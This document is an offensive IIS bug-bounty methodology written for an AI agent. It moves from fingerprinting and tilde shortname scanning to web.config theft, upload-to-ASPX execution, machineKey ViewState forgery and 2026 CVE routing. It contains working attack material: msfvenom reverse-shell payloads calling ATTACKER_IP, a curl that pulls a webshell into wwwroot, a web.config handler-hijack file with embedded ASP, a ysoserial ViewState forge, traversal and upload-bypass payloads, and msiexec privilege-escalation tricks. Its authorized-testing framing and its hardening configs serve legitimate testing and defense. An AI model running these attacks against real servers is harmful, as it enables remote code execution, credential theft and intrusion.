---
technology: "IIS (Internet Information Services)"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.1
source: "field-grounded methodology v1.0; enrichment supplement 2026-12-03 verified against primary advisories"
last-refresh: 2026-12-03
provenance: "field-grounded (63 evidence files: 15 with command-context chains — upload-hijack RCE, shortname recon, traversal-to-machineKey, ViewState forge, webshell delivery, kernel privesc — plus banner evidence across the rest) + upstream: Dalili tilde paper (secproject), Dalili 'web.config for fun & profit' (2014), MSRC MS10-065/MS10-070, CVE-2017-7269 advisories. Rewritten commands use lab-safe placeholders. 2026-12-03 enrichment: expanded phases toward the FastAPI methodology standard (preconditions, expected outputs, decision points, evidence capture, VULNERABLE/SECURE config pairs, volume discipline, coverage closeout); current-year CVEs and live machineKey/ViewState technique verified against MSRC/NVD (CVE-2026-70024, CVE-2026-119961, CVE-2026-47291, CVE-2026-49975), Unit 42 GoldMelody/TGR-CRI-0045 report (leaked-key ViewState, Jul 2025), SANS ISC + Microsoft on SharePoint ToolShell (CVE-2025-53770/53771), and Rapid7/Nmap/Microsoft IIS-support docs for the tilde oracle."
---

# IIS bug bounty methodology

Target model: an IIS web server (any version, overwhelmingly 7.5/8.5/10.0 today)
identified by banner or behavior, with some combination of content discovery,
file upload, config disclosure, or ASP.NET ViewState surfaces. Companion
overview: [[iis|IIS]].

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Shortname 8.3 disclosure (tilde) | IIS, tilde not stripped | yes | Hidden file/dir names (first 6 chars + ext) — recon, Medium |
| web.config disclosure | traversal / backup files / static-handler misconfig | usually | Conn strings + `<machineKey>` — High; RCE via ViewState |
| Upload → handler hijack | writable web-reachable dir, upload allows any config/extension | usually | RCE — Critical |
| machineKey theft → ViewState deserialization | leaked validationKey+decryptionKey, ASP.NET WebForms | if key leaked | RCE — Critical |
| CVE-2017-7269 ExplodingCan | IIS 6.0 + WebDAV (Server 2003 R2) | yes | RCE — Critical |
| MS10-070 padding oracle (CVE-2010-3332) | unpatched 2010-era .NET 1.1–4.0 | yes | Web.config decryption, session forge — High |
| NTFS parser quirks (`;.jpg`, `::$DATA`, trailing dot) | upload denylist / static serving of scripts | yes | Source disclosure or upload bypass — Medium→Critical |

Read the table top-to-bottom as the engagement order of operations. The single
sentence that organizes everything below: **on IIS, the file extension chooses
the interpreter and any writable directory can supply its own `web.config` — so
every finding is some path from "I can place bytes" or "I can read a config" to
"the extension/handler map now runs my code."** The two highest-paying realities
in current engagements are (1) a leaked or default `<machineKey>` turns
ASP.NET WebForms `__VIEWSTATE` into unauthenticated RCE — the live 2025–2026
technique (Phase 4), and (2) an upload filter that checks extensions but not
config content loses to a one-line handler remap (Phase 3). Phases 0–2 build the
map (cheap, pre-auth, low-noise); Phases 3–4 are where the payouts are and are
state-changing — gate them. Phase 5 is CVE routing, weighted to the box's age.

### Scope and volume discipline (what NOT to do at volume)

Everything in Phases 0–2 is single-request and safe to run unattended. The
expensive/destructive moves are concentrated and must be gated:

- **Shortname scanning is high-volume by design.** The scanner issues hundreds
  to thousands of wildcard requests per directory. On a monitored target it is
  the loudest thing you will do pre-auth — run it against one path at a time,
  not the whole site, and expect WAF/IPS alerts. It is recon, not exploitation:
  never treat a disclosed 8.3 name as a finding on its own.
- **Never overwrite the application root's live `web.config`.** Planting a
  handler-hijack config (Phase 3b) in the *app root* breaks the site — a
  denial-of-service you did not intend and cannot quietly undo. Plant it only in
  the isolated upload directory, and record the exact path you wrote.
- **Forging `__VIEWSTATE` with a leaked key is remote code execution.** It is
  the single most consequential action in this document. Fire exactly one
  benign-command proof (`whoami`, `hostname`), capture it, and stop — do not
  stage tools, create accounts, or iterate commands outside an engagement whose
  rules of engagement explicitly authorize post-exploitation.
- **Upload-filter fuzzing is state-changing.** Each bypass attempt writes a file
  server-side. Enumerate deliberately (the execution ladder below), do not Burp
  Intruder a 10k-extension list, and delete every artifact you land.
- **The 2026 memory-safety CVEs (Phase 5) are crash primitives.** HTTP.sys and
  IIS buffer/UAF bugs are proven by patch level and a safe fingerprint, not by
  firing an overflow at a production worker. Assert the version; do not detonate.

## Phase 0 — Fingerprint and version-pin

```bash
nmap -p 80,443,8080 -sV --script http-headers,http-title 198.51.100.10
# |_ http-server-header: Microsoft-IIS/10.0        <- version banner (default on)

curl -sI https://198.51.100.10/ | grep -iE 'server|x-powered-by|x-aspnet-version'
# Server: Microsoft-IIS/10.0
# X-Powered-By: ASP.NET    (or X-AspNet-Version: 4.0.30319 — managed code confirmed)

# aspnet_client at the root = ASP.NET wiring; classic recon marker
curl -s -o /dev/null -w "%{http_code}\n" https://198.51.100.10/aspnet_client/
```

Version → OS mapping (upstream, Microsoft lifecycle docs):

| Banner | OS generation | Engagement meaning |
|---|---|---|
| IIS/6.0 | Server 2003 (EOL) | ExplodingCan era; unpatched forever |
| IIS/7.5 | Server 2008 R2 | No Defender; kernel-exploit privesc likely (observed) |
| IIS/8.5 | Server 2012 R2 | Legacy but common on intranet apps |
| IIS/10.0 | Server 2016/2019/2022 | Current; hunt misconfig, not CVE |

Caveat on the banner: `Microsoft-IIS/10.0` has been stable since Server 2016, so
it pins the OS only to "2016-or-newer," not a precise build. The banner is also
removable (`removeServerHeader` in `requestFiltering`, or a reverse proxy
rewriting it) — its *absence* is not evidence of a non-IIS target. Corroborate
with secondary tells before asserting IIS: the default error-page styling, an
`X-AspNet-Version`/`X-AspNetMvc-Version` header, a `.aspx`/`.asmx` route that
returns a 500 with a yellow-screen-of-death stack trace, or a `Set-Cookie:
ASP.NET_SessionId`. HTTP.sys itself (the kernel listener beneath IIS, WinRM and
WCF) answers before any site does — a bare malformed request answered with a
Microsoft-style 400 is an http.sys tell even when no site banner leaks.

Decision: banner version older than 8.5 → check Phase 5 CVEs first. Any version →
Phase 1 shortname scan (cheap, pre-auth). Current build (10.0) → do **not** skip
Phase 5: the 2026 advisories (HTTP.sys and IIS core RCE) hit fully patched-OS
generations, so version-pin by patch level where you can (an absolute build from
a leaked error page or an `If-Modified-Since` probe), not by the banner alone.

**Evidence to capture (Phase 0):** the verbatim `Server` line and any
`X-AspNet*` headers; one default 404 and one 500 body (your diff baselines for
later phases); the `aspnet_client` status code. One screenshot or saved response
per tell — enough to assert "this is IIS x.y running managed code" in a report
without re-probing.

## Phase 1 — Shortname 8.3 disclosure (tilde scan)

Disclosed 2010 (GET vector, Soroush Dalili & Ali Abbasnejad); newer builds remained
vulnerable via OPTIONS. The oracle distinguishes existence by status code:

```http
GET /*~1*/.aspx HTTP/1.1        -> IIS 6: 404 = shortname EXISTS, 400 = not
OPTIONS /*~1*/.aspx HTTP/1.1    -> newer: 404 = exists, 200 = not
GET /a*~1*/.aspx                -> 404: some file starts with "a"
GET /ab*~1*/.aspx               -> 400: second char is not "b"
GET /a%3f%3f%3f%3f%3f~1*/.aspx  -> 404: name is >= 6 chars (%3f = ? wildcard)
```

Automated (the observed default):

```bash
java -jar /opt/iis-shortname-scanner/iis_shortname_scanner.jar 2 20 \
  http://198.51.100.10:80/
# Output lines name short files/dirs, e.g.: TRANSF~1.ASP, UPLOAD~1
# Feed the 6 revealed chars + extension into a targeted wordlist:
#   transfer.aspx, uploadedfiles   (then confirm with dirsearch/gobuster)
```

Extras from the original paper: `::$Index_Allocation` appended to an
auth-protected directory (`/AuthNeeded::$Index_Allocation/*~1*/.aspx`) bypassed
Basic/Windows auth on affected builds to probe inside the folder; `::$data`
served file contents as text on IIS 6 and earlier (`.aspx::$DATA` = source
disclosure).

What it buys you: hidden upload panels, admin pages, and backup files that no
wordlist would find. What it does not: file contents — pair with Phase 2.

**Precondition / fast existence check.** The oracle only works when NTFS 8.3
short-name generation is on for the volume *and* IIS resolves the tilde. Confirm
in one request before committing the scanner: a request for a path containing
`*~1*` that returns a *different* status than a known-bad path is the tell.

```bash
# 404 on the ~1 wildcard but 400/200 on a guaranteed-absent plain name = oracle live
curl -s -o /dev/null -w "wildcard=%{http_code}\n" \
  "http://198.51.100.10/*~1*/a.aspx"
curl -s -o /dev/null -w "control=%{http_code}\n" \
  "http://198.51.100.10/zzdoesnotexistzz/a.aspx"
```

Decision points:
- **Oracle live → run the scanner against one directory**, not the whole host
  (volume discipline above). Newer builds answer the GET vector with a uniform
  code; switch the tool/probe to `OPTIONS` (Soroush Dalili's 2014 refinement —
  no CVE was ever assigned to the family) when GET stops differentiating.
- **Oracle dead** (identical codes) → 8.3 generation is disabled
  (`NtfsDisable8dot3NameCreation=1`, the Microsoft-documented mitigation) or a
  proxy normalizes the path. Skip to Phase 2; do not burn thousands of requests
  against a volume that cannot answer.

Expected scanner output and how to consume it:

```
# iis_shortname_scanner.jar / Metasploit auxiliary/scanner/http/iis_shortname_scanner
# / Nmap http-iis-short-name-brute all emit the same primitive:
Dir:  UPLOAD~1          -> directory, first 6 chars "upload"
File: TRANSF~1.ASP      -> file "transf*.asp" — extension known, chars 7+ unknown
```

You recover the **first six characters and the 3-char extension**, never the full
name. Turn each stub into a targeted wordlist (`transfer.aspx`, `transform.asp`,
`transfers.asp`) and confirm real paths with a low-rate dirsearch/gobuster pass —
the short name is a lead, the confirmed 200 is the finding.

**Evidence to capture (Phase 1):** the one-request oracle proof (wildcard vs
control codes), the scanner's raw stub list, and — critically — the *confirmed*
full paths you resolved from those stubs with their status codes. Report the
disclosure as "information disclosure enabling targeted discovery of
`/admin-upload.aspx`," not as a bare list of 8.3 fragments.

## Phase 2 — web.config hunting

`web.config` is per-directory XML holding handler maps, connection strings,
and `<machineKey>` — the single most valuable file on an ASP.NET target.

Forms seen in the field (all pre-auth, all simple HTTP):

```bash
# direct fetch + backups
curl -s https://198.51.100.10/web.config{,.old,.txt,.bak}
# dirsearch finding: "/web.config (Status: 200)"

# traversal in download parameters
curl -sv "https://198.51.100.10/Home/Download?fileName=../../Web.config"
curl -sv "https://198.51.100.10/?file=....//web.config"      # filtered-dot bypass
```

Extract in priority order:
1. `<machineKey validationKey=... decryptionKey=... validation="SHA1" decryption="AES">`
   → Phase 4 (ViewState RCE).
2. Connection strings (`connectionString=`) → DB creds, often reused.
3. `<handlers>` / `<httpHandlers>` blocks → which extensions execute here.
4. `appSettings` → internal paths, API keys.

Observed chains that ended here: traversal → validationKey;
`file=../web.config` → machineKey → RCE; arbitrary file read →
`web.config.old` → FTP/phish creds; traversal → DLL names →
source recovery for a deserialization bug.

**Expected outputs / decision points.** A direct `GET /web.config` that returns
200 with XML is the jackpot but the rarest case — by default IIS maps `.config`
to a handler that returns **404** (hidden segment) or **403/404** rather than the
file body. So treat the three vectors as a decision tree: direct 200 → read it;
direct 403/404 → pivot to **backup extensions** (`.old/.bak/.txt/.save/~`, and
editor swap files `web.config.swp`) which are served as *static text* because the
appended extension is not in the handler map; both fail → pivot to a **traversal
or download parameter** (`?file=`, `?download=`, `?path=`, `Response.WriteFile`
endpoints), where the app reads the file for you and the static-handler
protection never applies. The dot-filter bypasses (`....//`, `..%2f`,
`%2e%2e%2f`, overlong UTF-8) belong to that third branch.

```xml
<!-- VULNERABLE — a static-file mapping that serves .config bytes verbatim -->
<!-- (seen when an admin "fixes" a download feature by adding a MIME map, or a
     dev maps .config to the static handler to serve a client config file) -->
<staticContent>
  <mimeMap fileExtension=".config" mimeType="text/xml" />
</staticContent>
<!-- Now GET /web.config returns the raw XML: machineKey + connection strings -->

<!-- SECURE — default + explicit deny: .config is a hidden segment and filtered -->
<security>
  <requestFiltering>
    <hiddenSegments>
      <add segment="web.config" />      <!-- default; keep it -->
      <add segment="bin" /><add segment="App_Data" />
    </hiddenSegments>
    <fileExtensions allowUnlisted="true">
      <add fileExtension=".config" allowed="false" />
      <add fileExtension=".bak"    allowed="false" />
      <add fileExtension=".old"    allowed="false" />
    </fileExtensions>
  </requestFiltering>
</security>
```

The secure side is the tell for the defender's mistake class: request filtering
only blocks the *exact* names/extensions listed, so a `.config.old` or a
traversal that never presents `.config` as the terminal extension sails through.
That gap is your Phase 2 finding when direct access is blocked.

**Evidence to capture (Phase 2):** the request that returned the config and the
*minimal* proof — the `<machineKey>` element's presence (redact the key values in
the report; capture them privately for Phase 4) and one connection-string line
with credentials redacted. Never dump the whole file into a report; prove "this
endpoint discloses `web.config` including `<machineKey>`" with one framed
request/response pair, and note every other path the same value appears on.

## Phase 3 — Upload → ASP/ASPX execution

The execution ladder — try extensions in this order when a denylist exists
(`.cer`/`.asa`/`.soap`/`.ashx`/`.asmx` are mapped to script handlers on default
and legacy configs; `.config` only matters via Phase 3b):

```
shell.aspx  shell.asp  shell.ashx  shell.asmx  shell.asa  shell.cer  shell.soap
```

Parser/name quirks that beat extension checks on older IIS:
`shell.asp;.jpg` (semicolon = parameter delimiter; pre-IIS 7 executed the part
before it), `shell.asp.` (trailing dot), `shell.aspx::$DATA` (ADS served the
raw source on legacy builds — also a source-disclosure trick), mixed case.

Weaponizing sources: msfvenom format `-f aspx`
(`msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=443 -f aspx > sh.aspx`,
observed), the stock `cmdasp.aspx` webshell at
`/usr/share/webshells/aspx/cmdasp.aspx` (observed), or drop a Sliver/
meterpreter stage with `curl ATTACKER_IP:9001/shell.aspx -o c:\inetpub\wwwroot\shell.aspx`
(observed).

Observed variants worth copying:
- **Rename-after-upload** (observed): upload `shell.txt` (only `.txt` allowed),
  then use the app's own file-manager *Copy/Rename* to change the extension to
  `.aspx`. The application's filter and its manager disagree — that gap is the bug.
- **3b. web.config handler hijack** (observed — the canonical). When *only*
  `.config` uploads are accepted, upload a config that routes `*.config`
  through the classic ASP ISAPI DLL and embed ASP in the config itself:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.config" verb="*"
           modules="IsapiModule"
           scriptProcessor="%windir%\system32\inetsrv\asp.dll"
           resourceType="Unspecified" requireAccess="Write"
           preCondition="bitness64" />
    </handlers>
    <security>
      <requestFiltering>
        <fileExtensions>
          <remove fileExtension=".config" />
        </fileExtensions>
        <hiddenSegments>
          <remove segment="web.config" />
        </hiddenSegments>
      </requestFiltering>
    </security>
  </system.webServer>
</configuration>
<%
  Set objShell = CreateObject("WScript.Shell")
  ' command execution inside web.config itself (Soroush Dalili 2014 technique)
%>
```

  Then request `/uploads/web.config` — the config executes as ASP. (Original
  research: "Upload a web-config File for Fun & Profit", 2014; weaponized PoC
  2018.) Handle with care: replacing the *application root's* live
  `web.config` breaks the site — plant it in the upload directory.

Decision ladder for an upload surface:
1. **Any-extension allowed** → drop `shell.aspx` directly, request it, confirm
   execution with a benign command. Done.
2. **Extension denylist** → walk the execution ladder above; the first one that
   both *lands* (upload accepted) and *executes* (request runs code) is the bug.
   A name that uploads but returns the raw source means that extension is mapped
   to the static handler here — not executable, keep walking.
3. **Only `.config` accepted** → Phase 3b handler-hijack (the canonical observed
   chain). Plant in the upload dir, never the app root.
4. **Upload lands but web-unreachable** (stored outside wwwroot, randomized name)
   → look for a path-disclosure or a file-manager rename/copy primitive
   (rename-after-upload above) before concluding it is unexploitable.

```xml
<!-- VULNERABLE — request filtering that denies .aspx but admits config/handlers -->
<requestFiltering>
  <fileExtensions allowUnlisted="true">     <!-- allowUnlisted=true is the bug -->
    <add fileExtension=".aspx" allowed="false" />
    <add fileExtension=".asp"  allowed="false" />
  </fileExtensions>
</requestFiltering>
<!-- .config .ashx .asa .cer .soap .asmx are all still allowed → execution ladder wins -->

<!-- SECURE — fail-closed allowlist: only the extensions the feature needs -->
<requestFiltering>
  <fileExtensions allowUnlisted="false">    <!-- deny everything not listed -->
    <add fileExtension=".png"  allowed="true" />
    <add fileExtension=".jpg"  allowed="true" />
    <add fileExtension=".pdf"  allowed="true" />
  </fileExtensions>
  <hiddenSegments><add segment="uploads" /></hiddenSegments>
</requestFiltering>
<!-- plus: store uploads outside wwwroot, serve via a handler that sets
     Content-Disposition: attachment and never maps the dir to a script handler -->
```

The structural lesson: `allowUnlisted="true"` with a denylist is not upload
security, because the IIS handler map is larger than any denylist a developer
remembers. Only an allowlist (`allowUnlisted="false"`) + an upload directory that
is not a script-execution context fails closed.

**Gating / evidence (Phase 3).** Uploading a shell is a state-changing action —
authorized engagements only. Minimize: upload one webshell that runs a single
read-only command (`whoami /all`, `hostname`), screenshot the output, then
**delete the artifact** and record the exact URL you wrote and removed. Capture
the upload request, the stored path, and the single command response — that
triplet is the PoC. Do not stage additional tooling or run a reverse shell unless
post-exploitation is explicitly in scope.

Post-exploitation note: `w3wp.exe` runs as the app-pool identity
(`IIS AppPool\<name>`), often with a writable `C:\inetpub\` and stale OS patch
level — the observed privesc from here is almost always kernel-exploit
suggestion (`multi/recon/local_exploit_suggester`) on 2008 R2-era boxes.
`SeImpersonatePrivilege` is typically held by the app-pool identity, so a
Potato-family token-impersonation primitive (observed as `updf.exe`, a
GodPotato build, in the 2025 GoldMelody campaign — Phase 4) is the common
app-pool → SYSTEM step where that privilege is present and in scope.

## Phase 4 — machineKey → ViewState deserialization RCE

When Phase 2 yields `<machineKey>` (or the target is an unpatched 2010-era
.NET — see padding oracle below), ASP.NET WebForms `__VIEWSTATE` becomes your
deserialization sink: forge a valid MAC using the leaked keys.

YSoSerial.Net under Linux (observed — verbatim workflow):

```bash
sudo apt install mono-complete wine winetricks -y
winetricks dotnet48
wine ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "whoami" \
  --path="/portfolio" --apppath="/" \
  --validationalg="SHA1" --validationkey=<LEAKED_VALIDATIONKEY> \
  --decryptionalg="AES" --decryptionkey=<LEAKED_DECRYPTIONKEY> \
  --islegacy --isdebug
# --isdebug prints the calculated __VIEWSTATEGENERATOR; it must match the
# target page's — if not, adjust --path (page path) and --apppath until equal.
# Then send the base64 payload as __VIEWSTATE in the page's POST form.
```

Checks before burning hours: the page must actually post `__VIEWSTATE`;
`enableViewStateMac` must be true (it forges only with the key — that is the
point); target `<pages>` config may set `viewStateEncryptionMode` (then you
need decryptionKey too — you have it). Weak-key history: legacy
targets with RC4-era keys and known `ViewStateUserKey` fall to the same forge.

### Why this is the headline technique in 2025–2026

The leaked/default-key → ViewState path is the live, actively-exploited class on
IIS right now, not a lab curiosity — so prioritize Phase 2 config disclosure
accordingly. Two verified threads define the current method:

- **GoldMelody / TGR-CRI-0045** (Unit 42, reported Jul 2025; activity Oct 2024–
  2025): an initial-access broker signed `__VIEWSTATE` payloads with **machine
  keys harvested from public leaked-key lists** — Blacklist3r's `MachineKeys.txt`
  and Microsoft MSTIC's `MachineKeys.csv` — not just keys stolen from a given
  target. The practical consequence: *any* ASP.NET server whose `<machineKey>`
  was copied from a tutorial, a vendor template, or a shared build is forgeable
  with keys you already have offline. Tooling was ysoserial.net's ViewState
  plugin with the **`XamlAssemblyLoadFromFile`** gadget, which loads a .NET
  assembly *in memory* inside `w3wp.exe` (nothing dropped to disk), single-shot
  per request, output returned in the HTTP response.
- **SharePoint "ToolShell"** (CVE-2025-53770 / CVE-2025-53771, with the
  CVE-2025-49704/49706 predecessors; exploited in the wild from ~Jul 2025): an
  unauthenticated reach to `ToolPane.aspx` via a crafted `Referer` leaks the
  server's machine keys, which are then used to forge ViewState for RCE and drop
  a webshell (`spinstall0.aspx`). It is the same primitive — *steal/guess the
  key, forge the ViewState* — wrapped in a product-specific pre-auth leak. On a
  SharePoint target, patch level **and** key rotation both matter: a patched
  server whose keys were stolen pre-patch stays forgeable until keys are rotated.

Decision points for the agent:
- **Have a `<machineKey>` from Phase 2** → forge directly (workflow above).
- **No key yet, but target is ASP.NET WebForms** → check the public key lists
  before assuming you need a leak; a default/tutorial key is a free win.
- **`enableViewStateMac="False"` in config** (grep `web.config`/`machine.config`)
  → you do not even need the key: an unencrypted, MAC-disabled ViewState
  deserializes attacker objects on pre-4.5-era behavior. This is the first thing
  to check because it is the cheapest.

```xml
<!-- VULNERABLE — MAC disabled (forgeable with NO key) AND a static shared key -->
<pages enableViewStateMac="false" />              <!-- no integrity check at all -->
<machineKey
  validationKey="…a value copied from a blog/tutorial/vendor template…"
  decryptionKey="…shared across every deployment of this product…"
  validation="SHA1" decryption="AES" />

<!-- SECURE — MAC on, per-deployment auto-generated keys, modern algorithms -->
<pages enableViewStateMac="true" viewStateEncryptionMode="Always" />
<machineKey
  validationKey="AutoGenerate,IsolateApps"
  decryptionKey="AutoGenerate,IsolateApps"
  validation="HMACSHA256" decryption="Auto" />
<!-- plus: set Page.ViewStateUserKey per-session (ties ViewState to the user);
     rotate keys after any suspected disclosure — a stolen key outlives a patch -->
```

**Indicators / evidence (Phase 4).** Forging ViewState is RCE — fire one benign
command (`whoami`), capture request + response, stop. A **failed** forge (wrong
`__VIEWSTATEGENERATOR`, wrong path, or MAC actually enforced with a key you do
not have) surfaces server-side as **ASP.NET Event ID 1316** (ViewState
verification failure) and typically an **HTTP 500** to you — use that as your
own "wrong parameters, adjust `--path/--apppath`" signal rather than hammering.
In the report, prove the single `whoami` result and name the disclosing config
path; recommend both patching *and* machine-key rotation, because rotation is the
only control that invalidates a key an attacker already copied.

## Phase 5 — CVE history that still pays

### Current-year advisories (2026) — verify by patch level, do not detonate

These hit **fully patched OS generations**, so the `10.0` banner does not clear a
target. They are memory-safety bugs: prove exposure by build/patch level and a
safe fingerprint (Phase 0), not by firing an overflow at a production worker.
Scores and some triggers below rest on third-party analysis where the MSRC/NVD
record was thin at refresh time — flagged inline; always gate on the MSRC entry.

| CVE | Component | Class / trigger | Affected / fixed | Notes |
|---|---|---|---|---|
| CVE-2026-70024 | IIS core | Stack-based buffer overflow → unauth network RCE | Server 2019/2022/2025 (NVD; patched builds not yet enumerated at refresh) | Published 2026-10-13; CVSS 9.8 (NVD). Highest-severity current IIS RCE — patch-level gate only |
| CVE-2026-119961 | IIS core | Race condition → use-after-free → unauth network RCE (`AC:H` — attacker must win the race) | Fixed in the Nov 10 2026 cumulative updates (e.g. Server 2025 build 10.0.26100.33822; 2022 10.0.20348.5870; 2019 10.0.17763.9487) | CVSS 8.1; MSRC "not publicly disclosed / not exploited," exploit maturity Unproven at refresh |
| CVE-2026-47291 | HTTP.sys (kernel, *under* IIS/WinRM/WCF) | 16-bit capacity integer overflow in `UlpParseNextRequest` → kernel pool overflow → RCE | Windows 10 1607+ through Server 2025; MSRC 2026-06-09 | CVSS Critical. ZDI notes the default header-buffer limit makes the overflow slow/hard to reach in practice — do not assume trivially exploitable; confirm patch level |
| CVE-2026-49975 | IIS | Memory allocation with excessive size value (resource exhaustion / DoS class) | per MSRC entry | Lower-severity sibling in the 2026 cluster; relevant as a crash/DoS note, not an RCE |

Routing: a current-build IIS target is a *patch-level* question — pull the exact
build from a leaked error page or a `Last-Modified` on a static asset and compare
against the fixed builds above, rather than concluding "10.0, probably fine." The
HTTP.sys bug (47291) answers before any site, so it is in scope even on a box
with no managed code at all.

### Historical CVEs (one-line context — techniques above are the product)

| CVE / bulletin | What | Where it still lives |
|---|---|---|
| CVE-2017-7269 "ExplodingCan" | Stack overflow in WebDAV `ScStoragePathFromUrl`, IIS 6.0 on Server 2003 R2, via long `If: <http://` header in PROPFIND; exploited in the wild since 2016; Equation Group tool (Shadow Brokers). MSRC never patched (EOL OS) — 0patch micropatches exist | EOL boxes in acquired networks, OT/SCADA perimeters |
| MS10-070 / CVE-2010-3332 | ASP.NET padding oracle in WebResource.axd ScriptResource.axd encryption — decrypt ViewState/cookies, forge, read `web.config`. Patched Sep 2010; Windows 2000 permanently exposed | Anything still on .NET 1.1–4.0 unpatched — overlaps Phase 4 (padbuster-style tools) |
| MS10-065 / CVE-2010-2730 | RCE in IIS FastCGI request handling (HTTP request path); IIS 5.1–7.5 | Server 2003/2008 era again |
| CVE-2010-2731 | IIS 7.5 authentication heap overflow | same era |

Adjacent Windows-Installer techniques that show up on IIS boxes (these are OS
features, not IIS bugs — verified as delivery/privesc patterns in the field):
`msfvenom -f msi` payloads run via `msiexec /quiet /i reverse.msi` (observed)
and MSI *repair* abuse (`msiexec /fa` plus an opportunistic lock on an
installer log to hijack a SYSTEM repair — observed with a PDF24 installer).
A Windows Installer *transform* (`.mst`) is another vehicle for modifying
installed packages in scope-repair scenarios; no credible upstream "IIS MSI
Transform RCE" CVE exists — treat MSI work as post-foothold privesc, not an
IIS attack.

## Quick reference — command cheat sheet

```bash
# fingerprint
curl -sI https://198.51.100.10/ | grep -i server           # Microsoft-IIS/x.y
nmap -sV -p80,443 --script http-headers 198.51.100.10
# shortname
java -jar iis_shortname_scanner.jar 2 20 http://198.51.100.10/
curl -X OPTIONS -o /dev/null -w "%{http_code}\n" https://198.51.100.10/*~1*/.aspx
# config hunting
for f in web.config web.config.old web.config.txt; do
  curl -s -o /dev/null -w "%{http_code} $f\n" https://198.51.100.10/$f; done
# payload build
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=443 -f aspx -o sh.aspx
# viewstate forge (see Phase 4 for full flags)
wine ysoserial.exe -p ViewState -g TypeConfuseDelegate --islegacy --isdebug ...
```

## Tool mapping (prose)

Nmap and curl carry fingerprinting; the Java-based iis shortname scanner
(`iis_shortname_scanner.jar`, Soroush Dalili's irsdl/iis-shortname-scanner)
and Metasploit's `auxiliary/scanner/http/iis_shortname_scanner` automate the
tilde oracle; dirsearch and gobuster with an IIS extension list (`aspx,asp,
config,ashx,asa`) do content discovery; Burp Intruder fuzzes upload extension
denylists (the observed method scrapes the MSDN extension list for candidate
names); msfvenom builds aspx/msi payloads; YSoSerial.Net (run under wine or
on Windows) forges ViewState with a leaked machineKey; the Metasploit
explodingcan/WebDAV-overflow modules cover CVE-2017-7269; padbuster-style
tooling covers MS10-070 oracles.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you
actively tried to *disprove*: a claim you attacked and could not break is
evidence; a checklist you ticked is not. For each, record the method, the exact
requests, the result, and the boundary you did not cross so any residual-risk
statement stays honest.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The server discloses hidden file/dir names via the tilde oracle | the `*~1*` wildcard and a control path return identical codes (8.3 generation off or path normalized) — Phase 1 |
| `web.config` (or a backup/traversal copy) is reachable and leaks `<machineKey>`/connection strings | direct access is filtered *and* no backup extension, download parameter, or traversal returns the bytes — Phase 2 |
| An upload surface can be made to execute code | every extension on the ladder is rejected or served static, `allowUnlisted="false"`, and the upload dir is not a script context — Phase 3 |
| A leaked/default/shared machine key forges a valid `__VIEWSTATE` | keys are per-deployment auto-generated, MAC is enforced, and no public-list key matches — Phase 4 |
| `enableViewStateMac` is disabled anywhere in the config tree | every `<pages>` scope leaves MAC on (no key-less forge) — Phase 4 |
| The box is exposed to a current-year IIS/HTTP.sys RCE | the deployed build is at or above the fixed build for CVE-2026-70024 / -119961 / -47291 — Phase 5 |
| A legacy CVE (ExplodingCan, padding oracle, FastCGI) applies | the OS/.NET generation and patch level rule it out — Phase 5 |

Two claims rarely closable from outside, name them as customer-side deployment
requirements rather than application properties: (1) whether a machine key was
copied *before* a later rotation/patch — a key an attacker already holds is only
invalidated by rotation, which you cannot observe remotely; (2) the exact patched
build behind a stripped banner and a CDN/WAF — assert "banner removed, build
unconfirmed" rather than guessing.

## References

Primary advisories and vendor/research sources consulted for the 2026-12-03
enrichment (version gates, triggers, and the live technique were verified here;
placeholders in commands are lab-safe and not from these sources):

- MSRC Security Update Guide, CVE-2026-70024 (IIS stack buffer overflow RCE) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70024
- NVD, CVE-2026-70024 — https://nvd.nist.gov/vuln/detail/CVE-2026-70024
- MSRC Security Update Guide, CVE-2026-119961 (IIS race condition / use-after-free RCE) — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-119961
- OpenCVE, CVE-2026-119961 — https://app.opencve.io/cve/CVE-2026-119961
- ZDI, "CVE-2026-47291: Remote Code Execution in the Windows HTTP.sys" — https://thezdi.com/blog/2026/7/9/cve-2026-47291-remote-code-execution-in-the-windows-httpsys
- NVD, CVE-2026-47291 (HTTP.sys integer overflow) — https://nvd.nist.gov/vuln/detail/CVE-2026-47291
- Invicti, CVE-2026-49975 (IIS excessive-size memory allocation) — https://www.invicti.com/runtime-sca-findings/web-server/internet-information-services/internet-information-services-memory-allocation-with-excessive-size-value-vulnerability-cve-2026-49975
- Unit 42, "GoldMelody's Hidden Chords: Initial Access Broker In-Memory IIS Modules Revealed" (TGR-CRI-0045, leaked machine keys → ViewState RCE) — https://unit42.paloaltonetworks.com/initial-access-broker-exploits-leaked-machine-keys/
- SANS ISC, "Stealing Machine Keys for fun and profit (or riding the SharePoint wave)" — https://isc.sans.edu/diary/32174
- SANS ISC, "Analyzing SharePoint Exploits (CVE-2025-53770, CVE-2025-53771)" — https://isc.sans.edu/diary/32138
- Rapid7, Metasploit `auxiliary/scanner/http/iis_shortname_scanner` — https://www.rapid7.com/db/modules/auxiliary/scanner/http/iis_shortname_scanner/
- Nmap NSE, `http-iis-short-name-brute` — https://nmap.org/nsedoc/scripts/http-iis-short-name-brute.html
- Microsoft IIS support blog, "IIS short name enumeration" (and `NtfsDisable8dot3NameCreation`) — https://techcommunity.microsoft.com/blog/iis-support-blog/iis-short-name-enumeration/3951320
- Soroush Dalili, tilde short-name disclosure research — https://soroush.secproject.com/
- Microsoft Learn, IIS `<requestFiltering>` (fileExtensions, hiddenSegments, removeServerHeader) — https://learn.microsoft.com/en-us/iis/configuration/system.webserver/security/requestfiltering/
- Microsoft Learn, ASP.NET `<machineKey>` and ViewState MAC (`enableViewStateMac`, `ViewStateUserKey`) — https://learn.microsoft.com/en-us/dotnet/api/system.web.ui.page.viewstateuserkey
